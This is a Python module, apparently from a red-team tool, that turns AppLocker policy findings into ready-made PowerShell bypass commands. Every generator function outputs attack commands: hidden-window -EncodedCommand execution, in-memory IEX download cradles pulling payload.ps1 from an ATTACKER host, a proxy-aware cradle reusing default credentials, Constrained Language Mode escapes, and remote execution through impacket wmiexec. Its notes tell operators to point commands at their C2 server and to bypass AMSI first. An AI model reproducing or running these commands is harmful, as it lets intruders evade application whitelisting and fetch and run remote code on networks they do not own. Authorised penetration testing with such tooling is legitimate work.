"""PowerShell bypass command generators for script rule evasion."""

from __future__ import annotations

from gatekeeper.analyser.models import PolicyFinding


def _ps_encoded_bypass(finding: PolicyFinding) -> list[dict]:
    """PowerShell -EncodedCommand bypass when .ps1 files are blocked."""
    return [
        {
            "title": "PowerShell EncodedCommand Bypass",
            "description": (
                "Execute PowerShell commands without .ps1 files using "
                "-EncodedCommand (Base64 UTF-16LE)"
            ),
            "command": (
                '# Encode a command (from Linux/PowerShell)\n'
                "# echo -n 'IEX(whoami)' | iconv -t UTF-16LE | base64 -w0\n\n"
                '# Execute encoded command\n'
                'powershell.exe -NoP -NonI -W Hidden -Enc <BASE64_PAYLOAD>'
            ),
            "notes": [
                "Bypasses .ps1 script blocking since no script file is used",
                "AppLocker script rules only block .ps1/.bat/.cmd/.vbs/.js FILES",
                "-NoP = NoProfile, -NonI = NonInteractive, -W Hidden = WindowStyle Hidden",
            ],
        },
    ]


def _ps_download_cradle(finding: PolicyFinding) -> list[dict]:
    """PowerShell download cradle variations."""
    return [
        {
            "title": "PowerShell Download Cradle",
            "description": "Download and execute payload in memory via PowerShell",
            "command": (
                '# IEX Download Cradle (most common)\n'
                "powershell.exe -NoP -NonI -W Hidden -c "
                '"IEX(New-Object Net.WebClient).DownloadString(\'http://ATTACKER/payload.ps1\')"\n\n'
                '# Invoke-WebRequest variant\n'
                "powershell.exe -NoP -c "
                '"IEX(Invoke-WebRequest -Uri http://ATTACKER/payload.ps1 -UseBasicParsing).Content"\n\n'
                '# .NET WebClient with proxy awareness\n'
                "powershell.exe -NoP -c "
                '"$w=New-Object Net.WebClient;$w.Proxy=[Net.WebRequest]::DefaultWebProxy;'
                '$w.Proxy.Credentials=[Net.CredentialCache]::DefaultCredentials;'
                "IEX($w.DownloadString('http://ATTACKER/payload.ps1'))\""
            ),
            "notes": [
                "Executes entirely in memory — no .ps1 file touches disk",
                "Replace ATTACKER with your C2/hosting server",
                "Proxy-aware variant useful in corporate environments",
                "May trigger AMSI if enabled — consider AMSI bypass first",
            ],
        },
    ]


def _ps_clm_bypass(finding: PolicyFinding) -> list[dict]:
    """PowerShell Constrained Language Mode bypass techniques."""
    return [
        {
            "title": "PowerShell CLM Bypass",
            "description": (
                "Bypass Constrained Language Mode (CLM) imposed by AppLocker"
            ),
            "command": (
                '# Check current language mode\n'
                '$ExecutionContext.SessionState.LanguageMode\n\n'
                '# Method 1: PowerShell v2 downgrade (if .NET 2.0 installed)\n'
                'powershell.exe -Version 2 -NoP -c "whoami"\n\n'
                '# Method 2: Use MSBuild to launch unrestricted PowerShell\n'
                '# (Combine with LOLBIN MSBuild bypass to spawn full-language PS)\n\n'
                '# Method 3: InstallUtil + custom .NET assembly that spawns PS\n'
                '# The spawned PowerShell runs in FullLanguage mode'
            ),
            "notes": [
                "AppLocker enforces CLM when script rules are active",
                "CLM blocks Add-Type, New-Object for non-allowed types, etc.",
                "PSv2 downgrade requires .NET Framework 2.0 (often removed)",
                "LOLBIN-spawned PowerShell often escapes CLM restrictions",
            ],
        },
    ]


def _script_gap_linux(finding: PolicyFinding) -> list[dict]:
    """Remote script bypass commands via impacket."""
    return [
        {
            "title": "Remote PowerShell Execution (No Script File)",
            "description": "Execute PowerShell commands remotely without .ps1 files",
            "command": (
                '# Encoded command via wmiexec\n'
                'wmiexec.py DOMAIN/user:pass@TARGET '
                '"powershell.exe -NoP -NonI -W Hidden -Enc <BASE64>"\n\n'
                '# Download cradle via wmiexec\n'
                'wmiexec.py DOMAIN/user:pass@TARGET '
                '"powershell.exe -NoP -c IEX(New-Object Net.WebClient)'
                '.DownloadString(\'http://ATTACKER/payload.ps1\')"'
            ),
            "notes": [
                "Script rules block .ps1 files but not inline commands",
                "Replace DOMAIN/user:pass@TARGET with valid credentials",
                "Replace ATTACKER with your hosting server",
            ],
        },
    ]


def _script_gap_windows(finding: PolicyFinding) -> list[dict]:
    """Local script bypass commands."""
    steps = []
    steps.extend(_ps_encoded_bypass(finding))
    steps.extend(_ps_download_cradle(finding))
    steps.extend(_ps_clm_bypass(finding))
    return steps


# Registry mapping commands_key to generator functions
POWERSHELL_COMMANDS = {
    "script_gap_linux": _script_gap_linux,
    "script_gap_windows": _script_gap_windows,
    "script_gap": _script_gap_windows,
}
